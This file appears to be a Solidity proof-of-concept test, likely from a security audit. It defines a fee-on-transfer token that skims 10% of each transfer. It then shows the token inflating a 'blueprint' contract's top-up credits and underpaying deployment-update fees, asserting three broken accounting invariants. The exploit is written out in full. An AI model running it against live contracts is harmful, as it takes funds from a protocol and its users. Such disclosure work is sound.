// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract FeeToken_9020_L02b2_r3 {
    string public name = "Fee Token";
    string public symbol = "FEE";
    uint8 public decimals = 18;
    mapping(address => uint256) public balanceOf;
    mapping(address => mapping(address => uint256)) public allowance;
    uint256 public totalSupply;

    event Transfer(address indexed from, address indexed to, uint256 value);
    event Approval(address indexed owner, address indexed spender, uint256 value);

    function mint(address to, uint256 amount) external {
        balanceOf[to] += amount;
        totalSupply += amount;
        emit Transfer(address(0), to, amount);
    }

    function approve(address spender, uint256 amount) external returns (bool) {
        allowance[msg.sender][spender] = amount;
        emit Approval(msg.sender, spender, amount);
        return true;
    }

    function transfer(address to, uint256 amount) external returns (bool) {
        _move(msg.sender, to, amount);
        return true;
    }

    function transferFrom(address from, address to, uint256 amount) external returns (bool) {
        uint256 allowed = allowance[from][msg.sender];
        require(allowed >= amount, "allowance");
        allowance[from][msg.sender] = allowed - amount;
        _move(from, to, amount);
        return true;
    }

    function _move(address from, address to, uint256 amount) internal {
        require(balanceOf[from] >= amount, "balance");
        balanceOf[from] -= amount;
        // 10% fee skimmed on every transfer: protocol receives less than requested
        uint256 received = amount * 9 / 10;
        balanceOf[to] += received;
        totalSupply -= amount - received;
        emit Transfer(from, to, received);
    }
}

contract Exploit_9020_L02b2_r3 is ExhibitHarness {
    FeeToken_9020_L02b2_r3 feeToken;
    address attacker = makeAddr("attacker");
    address worker = makeAddr("worker");
    address feeWallet = address(0x7D8be0Dd8915E3511fFDDABDD631812be824f578);
    bytes32 projId = bytes32(uint256(0xdeadbeef1));
    string prop = "proposal";
    string url = "https://app.crestal.network";

    function _setup() private {
        feeToken = new FeeToken_9020_L02b2_r3();
        feeToken.mint(attacker, 1_000e18);
        // admin registers the attacker's token as a payment address (no allow-listing vetting)
        blueprint.addPaymentAddress(address(feeToken));
        blueprint.setUpdateCreateAgentTokenCost(address(feeToken), 100e18);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1); // admin must list the attacker's token as a payment address
        _setup();
        _attacker(attacker);
        _measureToken(address(feeToken));
        _protocol(feeWallet);

        // ---- Step 1: inflate userTopUpMp credit via fee-on-transfer token ----
        vm.startPrank(attacker);
        feeToken.approve(address(blueprint), type(uint256).max);
        blueprint.userTopUp(address(feeToken), 100e18);
        vm.stopPrank();

        uint256 credited = blueprint.userTopUpMp(attacker, address(feeToken));
        uint256 received = feeToken.balanceOf(feeWallet);
        // Broken invariant #1: credited balance exceeds funds actually collected (100e18 vs 90e18)
        assertTrue(credited > received, "no accounting inflation");
        assertEq(credited, 100e18, "credit not full amount");
        assertEq(received, 90e18, "fee wallet received full amount?");
        _impact("broken_invariant", 1); // userTopUpMp credit != tokens actually collected

        // ---- Step 2: consume via updateWorkerDeploymentConfig on a real request ----
        vm.startPrank(attacker);
        bytes32 reqId = blueprint.createAgentWithToken(projId, prop, address(0), url, address(feeToken));
        vm.stopPrank();
        vm.prank(worker);
        blueprint.submitDeploymentRequest(projId, reqId);

        uint256 walletBefore = feeToken.balanceOf(feeWallet);
        vm.prank(attacker);
        blueprint.updateWorkerDeploymentConfig(address(feeToken), projId, reqId, "newConfig");
        uint256 actuallyPaid = feeToken.balanceOf(feeWallet) - walletBefore;

        // Broken invariant #2: update cost is 100e18 but only 90e18 actually reached the protocol
        assertTrue(actuallyPaid < 100e18, "no underpayment via fee-on-transfer token");
        assertEq(actuallyPaid, 90e18, "protocol charged full cost in real tokens?");
        _impact("broken_invariant", 2); // recorded op cost (100e18) != tokens actually received (90e18)

        // Broken invariant #3: the inflated userTopUpMp credit is never debited by
        // updateWorkerDeploymentConfigCommon — accounting is fully disconnected from payments
        assertEq(
            blueprint.userTopUpMp(attacker, address(feeToken)),
            100e18,
            "userTopUpMp credit was consumed/debited"
        );
    }
}
